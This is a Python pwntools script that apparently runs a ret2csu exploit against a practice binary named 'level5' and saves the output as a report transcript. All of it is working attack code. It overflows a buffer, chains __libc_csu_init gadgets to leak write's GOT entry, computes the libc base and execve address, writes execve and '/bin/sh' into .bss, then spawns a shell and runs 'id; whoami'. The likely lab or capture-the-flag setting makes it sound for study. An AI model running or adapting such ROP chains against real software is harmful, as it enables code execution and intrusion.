#!/usr/bin/env python3
"""Run the user's level5/ret2csu exploit and save a transcript for the report."""
from __future__ import annotations

import time
from pathlib import Path

from pwn import ELF, context, p64, process, u64

ROOT = Path(__file__).resolve().parent.parent
context.log_level = "error"
libc = ELF("/lib/x86_64-linux-gnu/libc.so.6", checksec=False)
level5 = ELF(str(ROOT / "bin" / "level5"), checksec=False)
sh = process(str(ROOT / "bin" / "level5"))

write_got = level5.got["write"]
read_got = level5.got["read"]
main_addr = level5.symbols["main"]
bss_base = level5.bss()
csu_front_addr = 0x400600
csu_end_addr = 0x40061A


def csu(rbx, rbp, r12, r13, r14, r15, last):
    payload = b"a" * 0x80 + b"b" * 8
    payload += p64(csu_end_addr)
    payload += p64(rbx) + p64(rbp) + p64(r12) + p64(r13) + p64(r14) + p64(r15)
    payload += p64(csu_front_addr) + b"a" * 0x38 + p64(last)
    sh.send(payload)
    time.sleep(0.4)


lines = ["(lby@192)-[~/Desktop/bin2]", "$ python3 exp_ret2csu.py"]
sh.recvuntil(b"Hello, World\n")
csu(0, 1, write_got, 8, write_got, 1, main_addr)
write_addr = u64(sh.recv(8))
lines.append(f"[*] Leaked write address: {hex(write_addr)}")
libc_base = write_addr - libc.symbols["write"]
lines.append(f"[+] Libc base address: {hex(libc_base)}")
execve_addr = libc_base + libc.symbols["execve"]
lines.append(f"[+] Execve address: {hex(execve_addr)}")

sh.recvuntil(b"Hello, World\n")
csu(0, 1, read_got, 16, bss_base, 0, main_addr)
sh.send(p64(execve_addr) + b"/bin/sh\x00")
sh.recvuntil(b"Hello, World\n")
csu(0, 1, bss_base, 0, 0, bss_base + 8, main_addr)
time.sleep(0.8)
sh.sendline(b"echo __PWNED__; id; whoami; exit")
time.sleep(0.8)
out = sh.recvall(timeout=3).decode("latin-1", "replace")
lines.extend(out.rstrip("\n").splitlines())
text = "\n".join(lines) + "\n"
(ROOT / "artifacts" / "ret2csu_success.txt").write_text(text, encoding="utf-8")
print(text, end="")
